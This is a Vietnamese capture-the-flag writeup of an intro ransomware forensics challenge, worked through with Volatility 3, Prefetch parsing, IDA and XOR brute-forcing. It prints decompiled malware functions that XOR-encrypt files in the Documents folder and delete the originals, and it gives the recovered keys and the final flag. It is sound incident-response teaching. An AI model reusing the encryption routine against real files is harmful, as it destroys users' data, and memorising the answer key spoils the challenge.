---
title: "BKSec Task - PF-ING"
description: "Intro to DFIR ransomware case: Volatility 3 memory forensics, Windows Prefetch (PECmd), IDA reversing and XOR decryption."
pubDate: 2026-05-05
lang: vi
category: writeup
ctf: "BKSec Task"
tags:
  - "Writeup"
  - "DFIR"
---

## 1. Analysis
* **Given:** Một file `.rar` tên `dist.rar`, mật khẩu giải nén: `k.eii_1s_just_a_cut3_l1ttl3_b1rb`.
* **Description:**
  * believe me, its just an intro to DFIR about ransom cases!
  * Note: Bài này không có câu hỏi phụ mà chỉ tìm thẳng flag!
  * Flag format `SNI{...}`

## 2. Investigation
* Đầu tiên, mình dùng mật khẩu đề cho để giải nén `dist.rar`, bên trong là một file `dump.rar` khác; giải nén `dump.rar` tiếp (không cần mật khẩu) ta thu được artifact tên `dump.dmp` - một file memory RAM dump:

![](/images/posts/bksec-pf-ing/pic1.png)

* Với file memory dump này, tất nhiên bài sẽ cần dùng tới **Volatility**, trong trường hợp này mình dùng Volatility 3.

* Tên bài cũng đã gợi ý một hint khá lớn - sử dụng `Prefetch`, nhưng cứ chạy Volatility với vài plugin cơ bản trước đã:

```bash
vol -f dump.dmp windows.cmdline
```

![](/images/posts/bksec-pf-ing/pic2.png)

![](/images/posts/bksec-pf-ing/pic3.png)

```bash
vol -f dump.dmp windows.cmdscan
```

![](/images/posts/bksec-pf-ing/pic4.png)

```bash
vol -f dump.dmp windows.psscan
```

![](/images/posts/bksec-pf-ing/pic5.png)

![](/images/posts/bksec-pf-ing/pic6.png)

* Mình cũng chạy thêm `netscan` và `pstree` nhưng không thu được nhiều. Tuy nhiên, `filescan` lại cho ra một số file khá đáng chú ý:

![](/images/posts/bksec-pf-ing/pic7.png)

* Mình thấy vài file có tên đáng ngờ dạng `<số>.dll`, nên thử dùng offset để trích xuất toàn bộ các file `.dll` đó:

![](/images/posts/bksec-pf-ing/pic8.png)

![](/images/posts/bksec-pf-ing/pic9.png)

* Tổng cộng có 7 file theo pattern đặt tên giống nhau, từ `1.dll` tới `8.dll`, nhưng thiếu `5.dll`. Sau khi trích xuất, mình chạy lệnh `file *` xem có thông tin gì mới từ các file dll này không:

![](/images/posts/bksec-pf-ing/pic10.png)

* Tất cả đều là file DLL giả, điều này càng làm chúng trở nên đáng ngờ hơn. Mình cũng chạy `strings -f *` nhưng không ra gì hữu ích. Tới đây mình hơi bị bí nên quay lại bám theo hint lớn ban đầu - `prefetch`.

* Nhưng hãy tổng hợp lại quá trình của mình trước đã: sau khi phân tích memory dump bằng các plugin cơ bản, mình mới chỉ nắm được các thông tin sau:
  * Username: Doli
  * Không có kết nối mạng nào tiết lộ trực tiếp flag hoặc hành vi của malware
  * Có một số file `.dll` đáng ngờ
  * `psscan` trông khá hợp lệ vì không thấy process độc hại hay masquerading nào, nhưng nếu prefetch không ra gì thì chúng ta sẽ cần đào sâu plugin này hơn.

* Giờ hãy đi vào **Prefetch** - một tính năng của Windows giúp tăng tốc thời gian khởi chạy ứng dụng. Khi một file thực thi được chạy, Windows có thể tạo một file `.pf` trong `C:\Windows\Prefetch\` để ghi lại các execution artifact.

* Một file Prefetch có thể chứa:
  - Tên chương trình đã chạy.
  - Số lần chạy (run count).
  - Thời điểm chạy gần nhất và các lần chạy trước đó.
  - Các file và module mà chương trình đã truy cập.
  - Các tham chiếu liên quan đến volume, thư mục và file.

* Mình dùng `filescan` kết hợp với `grep` để tìm toàn bộ file `.pf` trong memory dump:

![](/images/posts/bksec-pf-ing/pic11.png)

* Có khá nhiều file prefetch xuất hiện. Tuy nhiên, có thể thấy `EDGE.EXE-B52DDC4D.pf` khá đáng ngờ vì tên file thực thi trông giống kỹ thuật masquerading (thay vì `msedge.exe`) và ít quen thuộc hơn các thành phần Windows thông thường. `CMD.EXE-4A81B364.pf` và `NOTEPAD.EXE-D8414F97.pf` cũng đáng xem xét vì có thể chứa thông tin hữu ích, nhưng ban đầu mình tập trung vào `edge.exe`.

* Cách tốt nhất để kiểm tra các artifact này là dùng `PECmd` của `Eric Zimmerman` [tại đây](https://ericzimmerman.github.io/). Công cụ này tự động parse file `.pf` sang dạng dễ đọc cho người phân tích. Giờ hãy trích xuất các file này ra máy để điều tra:

![](/images/posts/bksec-pf-ing/pic12.png)

![](/images/posts/bksec-pf-ing/pic13.png)

![](/images/posts/bksec-pf-ing/pic14.png)

* Như ta có thể thấy, trong mục `File referenced`, có toàn bộ các file `<số>.dll` mà mình tìm thấy ở các bước trước, hơn nữa còn có một file tên `flag.txt`; điều này chứng minh `edge.exe` chắc chắn đã truy cập các file `.dll` này, khiến `edge.exe` càng đáng nghi hơn.

* Vì vậy bước tiếp theo của mình là trích xuất chương trình này ra để phân tích:

![](/images/posts/bksec-pf-ing/pic15.png)

* Mình cũng ném malware lên `VirusTotal` xem có nhận diện được chính xác không, nhưng kết quả không tốt lắm:

![](/images/posts/bksec-pf-ing/pic16.png)

* Tuy nhiên, khi phân tích tĩnh malware bằng `strings`, mình thấy một dòng nhắc tới mã hóa và `xorkey` như sau:

![](/images/posts/bksec-pf-ing/pic17.png)

* Tới đây mình dùng `IDA` để phân tích sâu hơn. Mở file trong IDA, mình tìm chuỗi đáng ngờ ở hình trên. Sau vài phút, mình thấy nó xuất hiện trong hàm `sub_7FF6571B1830()`:

![](/images/posts/bksec-pf-ing/pic18.png)

```c
int sub_7FF6571B1830()
{
  unsigned int v1; // eax
  CHAR FileName[272]; // [rsp+30h] [rbp-50h] BYREF
  struct _WIN32_FIND_DATAA FindFileData; // [rsp+140h] [rbp+C0h] BYREF
  char v4[272]; // [rsp+280h] [rbp+200h] BYREF
  char v5[272]; // [rsp+390h] [rbp+310h] BYREF
  CHAR Str[272]; // [rsp+4A0h] [rbp+420h] BYREF
  CHAR pszPath[271]; // [rsp+5B0h] [rbp+530h] BYREF
  unsigned __int8 v8; // [rsp+6BFh] [rbp+63Fh]
  HANDLE hFindFile; // [rsp+6C0h] [rbp+640h]
  int v10; // [rsp+6CCh] [rbp+64Ch]

  hFindFile = (HANDLE)-1LL;
  v10 = 0;
  SHGetFolderPathA(0, 5, 0, 0, pszPath);
  SHGetFolderPathA(0, 28, 0, 0, Str);
  strcat(Str, "\\Temp");
  sub_7FF6571B17E4(Str);
  sub_7FF6571B1591(FileName, 260, "%s\\*", pszPath);
  hFindFile = FindFirstFileA(FileName, &FindFileData);
  if ( hFindFile == (HANDLE)-1LL )
    return sub_7FF6571B1540("Error finding files in Documents\n");
  v1 = sub_7FF6571B15DB(0);
  srand(v1);
  do
  {
    if ( (FindFileData.dwFileAttributes & 0x10) == 0 )
    {
      sub_7FF6571B1591(v5, 260, "%s\\%s", pszPath, FindFileData.cFileName);
      sub_7FF6571B1591(v4, 260, "%s\\%d.dll", Str, ++v10);
      v8 = sub_7FF6571B1652(v5, v4);
      if ( v8 )
      {
        sub_7FF6571B1540("Encrypted %s -> %s with XOR key: 0x%02x\n", FindFileData.cFileName, v4, v8);
        if ( remove(v5) )
          perror("Error deleting original file");
        else
          sub_7FF6571B1540("Deleted original file: %s\n", v5);
      }
      else
      {
        sub_7FF6571B1540("Failed to encrypt file: %s\n", FindFileData.cFileName);
      }
    }
  }
  while ( FindNextFileA(hFindFile, &FindFileData) );
  return FindClose(hFindFile);
}
```

* May mắn là mình có sẵn chút kiến thức về C nên nhanh chóng hiểu được logic của hàm này:
  * Dùng `SHGetFolderPathA` để lấy đường dẫn `C:\Users\Doli\Documents` và `C:\Users\Doli\AppData\Local`:
    * Tham số thứ hai của [SHGetFolderPathA](https://learn.microsoft.com/en-us/windows/win32/api/shlobj_core/nf-shlobj_core-shgetfolderpatha) tương ứng với [CSIDL](https://learn.microsoft.com/en-us/windows/win32/shell/csidl)
    * Trong trường hợp này, CSIDL 5 là `CSIDL_PERSONAL` (`FOLDERID_Documents`), còn CSIDL 28 (0x1c) là `CSIDL_LOCAL_APPDATA` (`FOLDERID_LocalAppData`)
  * Nối thêm chuỗi để trỏ tới `C:\Users\Doli\AppData\Local\Temp` bằng `strcat()`
  * Dùng vòng lặp duyệt qua tất cả các file trong `Documents\*`, với mỗi file:
    * Lấy tên file, sau khi XOR thì lưu file đầu ra vào `C:\Users\Doli\AppData\Local\Temp` theo định dạng tên `<counter>.dll`
    * Xóa file gốc

* Ta cũng thấy kết quả của `sub_7FF6571B1652` được gán vào biến **v8** trước khi kiểm tra và in ra dòng `Encrypted %s -> %s with XOR key: 0x%02x\n`, nên `sub_7FF6571B1652` chính là hàm XOR:

```c
__int64 __fastcall sub_7FF6571B1652(const char *a1, const char *a2)
{
  FILE *v3; // [rsp+28h] [rbp-28h]
  unsigned __int8 v4; // [rsp+37h] [rbp-19h]
  void *Buffer; // [rsp+38h] [rbp-18h]
  int v6; // [rsp+44h] [rbp-Ch]
  FILE *Stream; // [rsp+48h] [rbp-8h]

  Stream = fopen(a1, "rb");
  if ( Stream )
  {
    fseek(Stream, 0, 2);
    v6 = ftell(Stream);
    rewind(Stream);
    Buffer = malloc(v6);
    if ( Buffer )
    {
      fread(Buffer, 1u, v6, Stream);
      fclose(Stream);
      v4 = rand() % 256;
      sub_7FF6571B15FA(Buffer, v6, v4);
      v3 = fopen(a2, "wb");
      if ( v3 )
      {
        fwrite(Buffer, 1u, v6, v3);
        fclose(v3);
        free(Buffer);
        return v4;
      }
      else
      {
        perror("Error opening destination file");
        free(Buffer);
        return 0;
      }
    }
    else
    {
      fclose(Stream);
      perror("Memory allocation error");
      return 0;
    }
  }
  else
  {
    perror("Error opening source file");
    return 0;
  }
}
```

* Dòng mấu chốt là `v4 = rand() % 256;`: hàm sinh một số ngẫu nhiên rồi lấy modulo 256, nên **v4** - khóa XOR chỉ nằm trong khoảng từ 0 đến 255, tức là rất dễ bruteforce khóa XOR để giải mã toàn bộ các file `.dll` về lại file gốc. Mình cũng biết malware truy cập các file gốc ngay trước khi tạo các file mã hóa, nên dựa vào output của `PECmd`, mình map được các file `dll` để kiểm tra magic bytes gốc bằng CyberChef:

```bash
# mapping
"1.dll": "055665242ec4617f8168f04958ff7b6f.jpg",
"2.dll": "450444469_429856146707886_776743093633115962_n.png",
"3.dll": "978-3-319-25512-5_5.pdf",
"4.dll": "flag.txt",
"6.dll": "my-beloved-wife.jpg",
"7.dll": "pcap_hanasuru.png",
"8.dll": "twibbon.png",
```

![](/images/posts/bksec-pf-ing/pic19.png)

* Vậy `xor_key` của `1.dll` là `0xb0`, sau khi XOR và render lại ảnh mình thu được:

![](/images/posts/bksec-pf-ing/decrypted/055665242ec4617f8168f04958ff7b6f.jpg)

* Làm tương tự với các file còn lại, toàn bộ `xor_key` là:

```bash
1.dll: 0xb0
2.dll: 0xd8
3.dll: 0x49
4.dll: 0x6b
6.dll: 0x84
7.dll: 0xd2
8.dll: 0x65
```

* Sau khi kiểm tra tất cả các file đã giải mã, mình tìm thấy flag nằm trong `my-beloved-wife.jpg`, tức là `6.dll`:

![](/images/posts/bksec-pf-ing/decrypted/my-beloved-wife.jpg)

## 3. Solution
1. **Kết quả:** Flag là: `SNI{intr0_t0_df1r_and_th1s_g1rl_is_w4y_b3tter_than_Chizuru}`
2. **Công cụ + Web đã dùng:**
   1. **Volatility 3**
   2. **VirusTotal**
   3. **CyberChef**
   4. **IDA**
   5. **PECmd**
